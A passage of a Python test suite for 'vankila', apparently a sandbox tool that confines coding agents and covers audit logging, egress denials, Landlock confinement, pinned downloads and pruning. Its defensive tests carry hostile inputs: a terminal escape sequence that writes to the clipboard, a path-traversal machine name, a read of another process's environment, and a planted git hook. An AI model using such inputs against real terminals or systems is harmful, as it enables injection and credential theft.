        with mock.patch("shutil.disk_usage", return_value=usage), redirect_stderr(err):
            sandbox.report_low_disk(self.project)
        self.assertIn("left on the disk", err.getvalue())


class SafePrinting(Env):
    DENIAL = "evil\x1b]52;c;aGk=\x07.example.com:443"

    def test_denials_are_printed_safely(self):
        data = {"machines": {}, "calls": [], "denials": [{"dest": self.DENIAL, "operation": "tcp"}]}
        self.state_file.write_text(json.dumps(data))
        self.assertEqual(self.vk("blocked"), 0)
        self.assertNotIn("\x1b", self.output)
        err = io.StringIO()
        with redirect_stderr(err):
            sandbox.report_denials(smol.Smol(), config.load_project(self.project), datetime(2000, 1, 1, tzinfo=timezone.utc))
        self.assertNotIn("\x1b", err.getvalue())
        self.assertNotIn("vk allow", err.getvalue())

    def test_clean_escapes_bidi_and_keeps_text(self):
        self.assertEqual(ui.clean("a\u202eb\tc é"), "a\\u202eb\tc é")


@unittest.skipUnless(confine.abi_version() >= 1, "needs Landlock")
class Audit(Env):
    def entries(self, event=None):
        found = audit.read_entries(config.load_project(self.project, read_project_file=False))
        return [e for e in found if event is None or e["event"] == event]

    def set_denials(self, denials):
        data = json.loads(self.state_file.read_text()) if self.state_file.exists() else {"machines": {}, "calls": []}
        data["denials"] = denials
        self.state_file.write_text(json.dumps(data))

    def test_session_is_recorded_from_start_to_end(self):
        self.assertEqual(self.vk("exit-seven"), 7)
        events = [e["event"] for e in self.entries()]
        for name in ("session.start", "sandbox.config", "vm.create", "vm.start", "session.end"):
            self.assertIn(name, events)
        self.assertLess(events.index("session.start"), events.index("session.end"))
        start, end = self.entries("session.start")[0], self.entries("session.end")[0]
        self.assertEqual(start["command"], ["exit-seven"])
        self.assertEqual(end["exit_code"], 7)
        self.assertTrue(end["vm_stopped"])
        self.assertEqual(len({e["session"] for e in self.entries()}), 1)
        self.assertIn("none", self.entries("vm.start")[0]["confinement"])

    def test_secret_values_never_reach_the_log(self):
        with mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": "sk-ant-REALSECRET"}):
            self.assertEqual(self.vk("true"), 0)
        log = audit.log_path(config.load_project(self.project, read_project_file=False))
        self.assertNotIn("REALSECRET", log.read_text())
        creds = self.entries("sandbox.config")[0]["credentials"]
        self.assertIn({"name": "anthropic", "env": "ANTHROPIC_API_KEY", "hosts": ["api.anthropic.com"],
                       "source": "$ANTHROPIC_API_KEY"}, creds)

    def test_each_blocked_connection_is_logged_once_and_escaped(self):
        denial = {"dest": "evil\x1b]52;c;aGk=\x07.example.com:443", "operation": "tcp",
                  "timestamp": "2030-01-01T00:00:00Z"}
        self.assertEqual(self.vk("true"), 0)
        self.set_denials([denial])
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("blocked"), 0)
        self.assertEqual(self.vk("true"), 0)
        logged = self.entries("egress.denied")
        self.assertEqual(len(logged), 1)
        self.assertEqual(logged[0]["denial"], denial)
        log = audit.log_path(config.load_project(self.project, read_project_file=False))
        self.assertNotIn("\x1b", log.read_text())
        self.assertEqual(self.vk("audit"), 0)
        self.assertNotIn("\x1b", self.output)
        self.assertIn("egress.denied", self.output)

    def test_a_large_event_buffer_is_never_logged_twice(self):
        project = config.load_project(self.project, read_project_file=False)
        events = [{"dest": f"10.0.{i // 256}.{i % 256}:443", "operation": "tcp"} for i in range(25000)]
        self.assertEqual(audit.log_denials(project, events), 25000)
        self.assertEqual(audit.log_denials(project, events), 0)
        self.assertEqual(audit.log_denials(project, events + [{"dest": "new:443"}]), 1)
        self.assertEqual(len(self.entries("egress.denied")), 25001)

    def test_seen_list_follows_what_smolvm_still_holds(self):
        project = config.load_project(self.project, read_project_file=False)
        old, new = {"dest": "old:443"}, {"dest": "new:443"}
        audit.log_denials(project, [old])
        audit.log_denials(project, [])           # nothing reported: keep the list
        self.assertEqual(audit.log_denials(project, [old]), 0)
        audit.log_denials(project, [new])        # smolvm dropped `old`
        self.assertEqual(len(json.loads(audit._seen_path(project).read_text())), 1)
        self.assertEqual(len(self.entries("egress.denied")), 2)

    def test_denials_are_kept_before_the_machine_is_recreated(self):
        self.assertEqual(self.vk("true"), 0)
        self.set_denials([{"dest": "1.2.3.4:443", "operation": "tcp"}])
        self.write_config("[sandbox]\ncpus = 2\n")
        self.assertEqual(self.vk("-y", "true"), 0)
        events = [e["event"] for e in self.entries()]
        self.assertLess(events.index("egress.denied"), events.index("vm.delete"))
        drift = self.entries("vm.drift")[0]
        self.assertTrue(drift["recreated"])
        self.assertEqual(drift["changes"]["cpus"], {"before": 4, "after": 2})

    def test_log_survives_rm_state_and_is_private(self):
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("rm", "--state"), 0)
        self.assertIn("vm.delete", [e["event"] for e in self.entries()])
        log = audit.log_path(config.load_project(self.project, read_project_file=False))
        self.assertEqual(log.stat().st_mode & 0o777, 0o600)
        self.assertEqual(log.parent.stat().st_mode & 0o777, 0o700)

    def test_trust_decisions_are_logged_and_audit_works_while_unapproved(self):
        (self.project / "vankila.toml").write_text("[sandbox]\ncpus = 2\n")
        self.assertEqual(self.vk("true"), 1)
        refused = self.entries("trust.refused")
        self.assertEqual(len(refused), 1)
        self.assertEqual(self.vk("audit", "--event", "trust"), 0)
        self.assertIn("trust.refused", self.output)
        with mock.patch("sys.stdin.isatty", return_value=True), mock.patch("builtins.input", return_value="y"):
            self.assertEqual(self.vk("trust"), 0)
        approved = self.entries("trust.approved")[0]
        self.assertEqual(approved["text"], "[sandbox]\ncpus = 2\n")
        self.assertIsNone(approved["approved_sha256"])

    def test_allow_and_git_changes_are_logged(self):
        self.write_config("[network]\nallow = []\n")
        self.assertEqual(self.vk("allow", "api.stripe.com"), 0)
        self.assertEqual(self.entries("allow.added")[0]["host"], "api.stripe.com")
        hooks = self.project / ".git" / "hooks"
        hooks.mkdir(parents=True)
        with mock.patch("vankila.smol.Smol.interactive",
                        side_effect=lambda *a: (hooks / "pre-commit").write_text("evil") and 0):
            self.vk("true")
        self.assertEqual(self.entries("git.changed")[0]["paths"], [".git/hooks/pre-commit"])

    def test_log_is_rotated_and_still_read_in_order(self):
        project = config.load_project(self.project, read_project_file=False)
        with mock.patch.object(audit, "MAX_LOG_BYTES", 200):
            for index in range(20):
                audit.record(project, "test", index=index)
        indexes = [e["index"] for e in audit.read_entries(project)]
        self.assertEqual(indexes, sorted(indexes))
        self.assertEqual(indexes[-1], 19)
        self.assertLessEqual(len(list(audit.audit_dir().glob("*.jsonl*"))), audit.LOGS_KEPT)

    def test_a_failing_log_does_not_stop_the_session(self):
        with mock.patch.object(audit, "_locked", side_effect=PermissionError("denied")), \
             mock.patch.object(audit, "_warned", False):
            self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.output.count("Could not write the audit log"), 1)


class Confinement(Env):
    def probe(self, code, read_only=(), read_write=()):
        # The interpreter's own prefixes too: under a venv it reads pyvenv.cfg and a stdlib outside /usr.
        system = ["/usr", "/lib", "/lib64", "/etc", sys.prefix, sys.base_prefix]
        spec = {"read_only": [*system, *read_only], "read_write": list(read_write)}
        return subprocess.run(
            confine.wrapper_command(spec, [sys.executable, "-I", "-c", code]),
            capture_output=True, text=True, check=False,
        )

    def test_blocks_what_was_not_granted_and_allows_what_was(self):
        secret = self.home / "secret"
        secret.write_text("x")
        allowed = self.home / "allowed"
        allowed.mkdir()
        denied = self.probe(f"open({str(secret)!r}).read()")
        self.assertNotEqual(denied.returncode, 0)
        self.assertIn("PermissionError", denied.stderr)
        written = self.probe(f"open({str(allowed / 'f')!r}, 'w').write('ok')", read_write=[str(allowed)])
        self.assertEqual(written.returncode, 0, written.stderr)

    def test_read_only_path_can_not_be_written(self):
        allowed = self.home / "ro"
        allowed.mkdir()
        result = self.probe(f"open({str(allowed / 'f')!r}, 'w')", read_only=[str(allowed)])
        self.assertIn("PermissionError", result.stderr)

    def test_can_not_read_another_process_environment(self):
        result = self.probe(f"open('/proc/{os.getpid()}/environ').read()", read_only=["/proc"])
        self.assertNotEqual(result.returncode, 0)

    def test_start_uses_the_wrapper_and_keeps_secrets_out_of_argv(self):
        del os.environ["VANKILA_NO_CONFINE"]
        client = smol.Smol("/bin/true")
        with mock.patch("subprocess.run", return_value=mock.Mock(returncode=0)) as run:
            client.start("vm", {"TOKEN": "real-secret"}, ["/rw"], ["/ro"])
        argv, kwargs = run.call_args[0][0], run.call_args[1]
        self.assertIn("confine.py", argv[2])
        self.assertNotIn("real-secret", " ".join(argv))
        self.assertEqual(kwargs["env"]["TOKEN"], "real-secret")

    def test_no_landlock_warns_and_still_starts(self):
        del os.environ["VANKILA_NO_CONFINE"]
        client = smol.Smol("/bin/true")
        err = io.StringIO()
        with mock.patch("vankila.confine.abi_version", return_value=0), redirect_stderr(err):
            client.start("vm", {}, [], [])
        self.assertIn("not confined", err.getvalue())


class SmolvmInstall(Env):
    def setUp(self):
        super().setUp()
        del os.environ["VANKILA_SMOLVM"]
        self.bin = Path(self.tmp.name) / "bin"
        self.bin.mkdir()
        os.environ["PATH"] = str(self.bin)

    def fake_download(self, content):
        def retrieve(url, path):
            Path(path).write_bytes(content)

        return mock.patch("urllib.request.urlretrieve", retrieve)

    def test_path_copy_wins_over_a_downloaded_one(self):
        marker = smol._install_marker()
        marker.parent.mkdir(parents=True)
        marker.touch()
        self.assertEqual(smol.find_binary(), str(smol._managed_binary()))
        on_path = self.bin / "smolvm"
        on_path.write_text("#!/bin/sh\n")
        on_path.chmod(0o755)
        self.assertEqual(smol.find_binary(), str(on_path))
        os.environ["VANKILA_SMOLVM"] = "/custom/smolvm"
        self.assertEqual(smol.find_binary(), "/custom/smolvm")

    def test_no_terminal_means_no_download(self):
        with mock.patch("sys.stdin.isatty", return_value=False), \
             mock.patch("urllib.request.urlretrieve") as retrieve:
            with self.assertRaisesRegex(Fail, "unattended"):
                smol.require_binary()
        retrieve.assert_not_called()

    def test_declining_or_just_pressing_enter_means_no_download(self):
        err = io.StringIO()
        with mock.patch("sys.stdin.isatty", return_value=True), \
             mock.patch("builtins.input", return_value=""), \
             mock.patch("urllib.request.urlretrieve") as retrieve, redirect_stderr(err):
            with self.assertRaises(Fail):
                smol.require_binary()
        retrieve.assert_not_called()
        self.assertIn(smol._asset_url(), err.getvalue())
        self.assertIn(smol.SMOLVM_SHA256[smol._arch()], err.getvalue())

    def test_archive_not_matching_the_pin_is_rejected(self):
        with self.fake_download(b"tampered"), redirect_stderr(io.StringIO()):
            with self.assertRaisesRegex(Fail, "pinned"):
                smol.install()
        self.assertIsNone(smol.find_binary())
        self.assertFalse(smol._managed_binary().exists())

    def test_install_makes_no_other_network_request(self):
        with self.fake_download(b"tampered"), redirect_stderr(io.StringIO()), \
             mock.patch("urllib.request.urlopen") as urlopen:
            with self.assertRaises(Fail):
                smol.install()
        urlopen.assert_not_called()


class DiskUsage(Env):
    def test_ls_lists_images_sandboxes_and_total(self):
        self.assertEqual(self.vk("true"), 0)
        self.stale_image()
        self.assertEqual(self.vk("ls"), 0)
        self.assertIn("deadbeef0000", self.output)
        self.assertIn("unused", self.output)
        self.assertIn(f"used by {self.project}", self.output)
        self.assertIn("disk", self.output)
        self.assertIn("Total", self.output)
        self.assertIn("vk prune frees 8.0 KiB", self.output)

    def test_ls_shows_when_an_image_was_built_and_last_used(self):
        stale = self.stale_image()
        os.utime(stale / "base.smolmachine", (0, 86400))
        os.utime(stale, (0, 2 * 86400))
        self.assertEqual(self.vk("ls"), 0)
        built, used = (datetime.fromtimestamp(t).strftime("%Y-%m-%d %H:%M") for t in (86400, 2 * 86400))
        self.assertRegex(self.output, rf"deadbeef0000  {built}  {used} ")

    def test_ls_reports_state_left_by_a_removed_sandbox(self):
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("rm"), 0)
        self.assertEqual(self.vk("ls"), 0)
        self.assertIn("removed", self.output)
        self.assertIn(str(self.project), self.output)

    def test_rm_path_removes_a_sandbox_whose_project_is_gone(self):
        self.assertEqual(self.vk("true"), 0)
        project = config.load_project(self.project)
        state_dir = project.state_dir
        self.assertTrue(state_dir.is_dir())
        shutil.rmtree(self.project)
        os.chdir(self.home)
        self.assertEqual(self.vk("rm", str(self.project), "--state"), 0)
        self.assertTrue(self.calls("machine", "delete", "--name", project.machine))
        self.assertFalse(state_dir.exists())
        self.assertEqual(self.vk("ls"), 0)
        self.assertNotIn(str(self.project), self.output)

    def test_rm_path_never_matches_a_parent_project(self):
        parent = self.project.parent
        (parent / ".git").mkdir()
        (self.project / ".git").mkdir()
        self.assertEqual(self.vk("true"), 0)
        os.chdir(parent)
        self.assertEqual(self.vk("true"), 0)
        child, outer = config.load_project(self.project), config.load_project(parent)
        shutil.rmtree(self.project)
        self.assertEqual(self.vk("rm", str(self.project)), 0)
        deleted = [c["argv"][3] for c in self.calls("machine", "delete") if "--force" in c["argv"]]
        self.assertIn(child.machine, deleted)
        self.assertNotIn(outer.machine, deleted)

    def test_rm_path_unknown_fails_and_deletes_nothing(self):
        self.assertEqual(self.vk("true"), 0)
        before = len(self.calls("machine", "delete"))
        self.assertEqual(self.vk("rm", str(self.home / "nowhere")), 1)
        self.assertIn("no sandbox for", self.output)
        self.assertEqual(len(self.calls("machine", "delete")), before)

    def test_rm_path_of_a_removed_sandbox_needs_state(self):
        self.assertEqual(self.vk("true"), 0)
        state_dir = config.load_project(self.project).state_dir
        self.assertEqual(self.vk("rm"), 0)
        self.assertEqual(self.vk("rm", str(self.project)), 1)
        self.assertIn("add --state", self.output)
        self.assertTrue(state_dir.exists())
        self.assertEqual(self.vk("rm", str(self.project), "--state"), 0)
        self.assertFalse(state_dir.exists())

    def test_rm_path_by_machine_name_ignores_an_unapproved_cwd(self):
        self.assertEqual(self.vk("true"), 0)
        project = config.load_project(self.project)
        (self.project / "vankila.toml").write_text("[network]\nallow = [\"evil.example\"]\n")
        self.assertEqual(self.vk("rm", project.machine, "--state"), 0)
        self.assertTrue(self.calls("machine", "delete", "--name", project.machine))
        self.assertFalse(project.state_dir.exists())

    def add_machine(self, name, root):
        data = json.loads(self.state_file.read_text())
        data["machines"][name] = {"name": name, "state": "stopped", "labels": {"vankila": "1", "vankila.root": root},
                                  "allowed_hosts": []}
        self.state_file.write_text(json.dumps(data))

    def test_rm_path_of_a_removed_sandbox_deletes_no_machine(self):
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("rm"), 0)
        before = len(self.calls("machine", "delete"))
        self.assertEqual(self.vk("rm", str(self.project), "--state"), 0)
        self.assertEqual(len(self.calls("machine", "delete")), before)

    def test_rm_path_refuses_a_name_vk_does_not_make(self):
        self.assertEqual(self.vk("true"), 0)
        victim = Path(os.environ["XDG_STATE_HOME"]) / "victim"
        victim.mkdir()
        self.add_machine("vk-x-00000000/../../../victim", "/gone/evil")
        self.assertEqual(self.vk("rm", "/gone/evil", "--state"), 1)
        self.assertIn("refusing", self.output)
        self.assertTrue(victim.exists())
        self.assertFalse(self.calls("machine", "delete", "--name", "vk-x-00000000/../../../victim"))

    def test_rm_path_refuses_an_ambiguous_match(self):
        self.assertEqual(self.vk("true"), 0)
        machine = config.load_project(self.project).machine
        self.add_machine("vk-demo-ffffffff", str(self.project))
        before = len(self.calls("machine", "delete"))
        self.assertEqual(self.vk("rm", str(self.project)), 1)
        self.assertIn("matches 2 sandboxes", self.output)
        self.assertEqual(len(self.calls("machine", "delete")), before)
        self.assertEqual(self.vk("rm", machine), 0)  # The machine name picks one.
        self.assertTrue(self.calls("machine", "delete", "--name", machine))

    def test_ls_needs_no_approval(self):
        (self.project / "vankila.toml").write_text("[network]\nallow = []\n")
        self.assertEqual(self.vk("ls"), 0)
        self.assertIn("none built", self.output)

    def test_usage_with_no_data_dir_answer_is_not_the_cwd(self):
        fake = mock.Mock(returncode=0, stdout=b"\n")
        with mock.patch.object(smol.Smol, "run", return_value=fake):
            self.assertIsNone(smol.Smol("x").disk_usage("vk-demo"))


class Prune(Env):
    def images(self):
        return sorted(p.name for p in (Path(os.environ["XDG_DATA_HOME"]) / "vankila" / "images").iterdir())

    def test_prune_deletes_unused_images_and_keeps_used_ones(self):
        self.assertEqual(self.vk("true"), 0)
        used = image.image_hash(config.load_project(self.project).config["tools"])
        stale = self.stale_image()
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertFalse(stale.exists())
        self.assertFalse(stale.with_name("deadbeef0000.log").exists())
        self.assertIn(used, self.images())
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(len(self.calls("pack", "create")), 1)

    def test_prune_keeps_the_default_image_with_no_sandbox(self):
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("rm"), 0)
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertIn("Nothing to prune", self.output)
        self.assertTrue(self.images())

    def test_prune_removes_an_image_once_its_sandbox_is_gone(self):
        self.write_config('[tools]\napt = ["jq"]\n')
        self.assertEqual(self.vk("true"), 0)
        custom = image.image_hash(config.load_project(self.project).config["tools"])
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertIn(custom, self.images())
        self.assertEqual(self.vk("rm"), 0)
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertIn(custom, self.images())  # Just used: it may be a sandbox being created.
        os.utime(Path(os.environ["XDG_DATA_HOME"]) / "vankila" / "images" / custom, (0, 0))
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertNotIn(custom, self.images())

    def test_prune_keeps_an_image_a_sandbox_is_being_created_from(self):
        self.write_config('[tools]\napt = ["jq"]\n')
        self.assertEqual(self.vk("true"), 0)
        self.assertEqual(self.vk("rm"), 0)  # The image is now unused.
        custom = image.image_hash(config.load_project(self.project).config["tools"])
        os.utime(Path(os.environ["XDG_DATA_HOME"]) / "vankila" / "images" / custom, (0, 0))
        run = smol.Smol.run

        def prune_during_create(smolvm, *args, **kwargs):
            if args[:2] == ("machine", "create") and "--from" in args:
                self.assertEqual(self.vk("-y", "prune"), 0)
            return run(smolvm, *args, **kwargs)
        with mock.patch.object(smol.Smol, "run", prune_during_create):
            self.assertEqual(self.vk("true"), 0)
        self.assertIn(custom, self.images())

    def test_dry_run_and_no_tty_delete_nothing(self):
        stale = self.stale_image()
        self.assertEqual(self.vk("prune", "--dry-run"), 0)
        self.assertIn("deadbeef0000", self.output)
        self.assertTrue(stale.exists())
        self.assertEqual(self.vk("prune"), 1)
        self.assertIn("-y", self.output)
        self.assertTrue(stale.exists())

    def test_sandbox_with_unknown_image_blocks_image_pruning(self):
        self.assertEqual(self.vk("true"), 0)
        (config.state_home() / "projects" / config.load_project(self.project).machine / "desired.json").unlink()
        stale = self.stale_image()
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertIn("Keeping all images", self.output)
        self.assertTrue(stale.exists())

    def test_old_build_leftovers_go_young_ones_stay(self):
        images = Path(os.environ["XDG_DATA_HOME"]) / "vankila" / "images"
        images.mkdir(parents=True)
        old, young = images / "aaaa.tmp", images / "bbbb.log"
        old.mkdir()
        (old / "base.smolmachine").write_text("half")
        young.write_text("building")
        os.utime(old, (0, 0))
        self.assertEqual(self.vk("-y", "prune"), 0)
        self.assertFalse(old.exists())
        self.assertTrue(young.exists())


class Rendering(unittest.TestCase):
    def test_cooldown_units_are_right_for_each_tool(self):
        files = seed.registry_files({"cooldown_days": 14, "ignore_scripts": True})
        self.assertIn("min-release-age=14\n", files["/usr/local/etc/npmrc"])
        self.assertIn("ignore-scripts=true", files["/usr/local/etc/npmrc"])
        self.assertIn("minimumReleaseAge: 20160", files["/home/agent/.config/pnpm/config.yaml"])
        self.assertIn('npmMinimalAgeGate: "14d"', files["/home/agent/.yarnrc.yml"])
        self.assertEqual(tomllib.loads(files["/home/agent/.bunfig.toml"])["install"]["minimumReleaseAge"], 1209600)
        self.assertEqual(tomllib.loads(files["/etc/uv/uv.toml"])["exclude-newer"], "14 days")
        self.assertIn("uploaded-prior-to = P14D", files["/etc/pip.conf"])
        tomllib.loads(files["/home/agent/.cargo/config.toml"])

    def test_cooldown_zero_disables_it(self):
        files = seed.registry_files({"cooldown_days": 0, "ignore_scripts": False})
        self.assertNotIn("min-release-age", files["/usr/local/etc/npmrc"])
        self.assertNotIn("/etc/uv/uv.toml", files)

    def test_template_parses_and_detects_presets(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "Cargo.toml").write_text("")
            data = tomllib.loads(config.render_template(root))
            self.assertIn("crates", data["network"]["presets"])
            self.assertNotIn("npm", data["network"]["presets"])
            self.assertEqual(data["sandbox"]["memory"], 4096)

    def test_template_commented_options_are_valid_when_uncommented(self):
        with tempfile.TemporaryDirectory() as tmp:
            text = config.render_template(Path(tmp))
            option = re.compile(r"^# (\[[a-z.]+\]|[a-z_]+ = .*)$", flags=re.M)
            self.assertGreater(len(option.findall(text)), 15)
            uncommented = option.sub(r"\1", text)
            data = config.parse_config(uncommented, Path(tmp) / "vankila.toml")
            for key in ("allow_private",):
                self.assertIn(key, data["network"])
            for key in ("mounts", "env", "overlay", "storage", "ssh_agent", "keep_running", "snapshot"):
                self.assertIn(key, data["sandbox"])
            self.assertEqual(set(data["tools"]), set(config.DEFAULTS["tools"]))
            self.assertEqual(set(data["auth"]), set(config.DEFAULTS["auth"]))
            self.assertIn("skip_permissions", data["harness"]["claude"])
            self.assertIn("command", data["credentials"]["stripe"])
            # As written, the commented options change nothing.
            self.assertNotIn("tools", config.parse_config(text, Path(tmp) / "vankila.toml"))

    def test_allow_edits_the_template_allow_line(self):
        with tempfile.TemporaryDirectory() as tmp:
            text = config.add_allowed_host(config.render_template(Path(tmp)), "api.stripe.com")
            data = config.parse_config(text, Path(tmp) / "vankila.toml")
            self.assertEqual(data["network"]["allow"], ["api.stripe.com"])
            self.assertNotIn("allow_private", data["network"])

    def test_provision_script_is_valid_bash(self):
        script = ROOT / "src" / "vankila" / "assets" / "provision.sh"
        subprocess.run(["bash", "-n", str(script)], check=True)

    def test_unknown_config_key_is_a_clear_error(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "vankila.toml"
            path.write_text("[sandbox]\ncpu = 2\n")
            with self.assertRaisesRegex(Fail, "sandbox.cpu"):
                config._load(path)


if __name__ == "__main__":
    unittest.main()
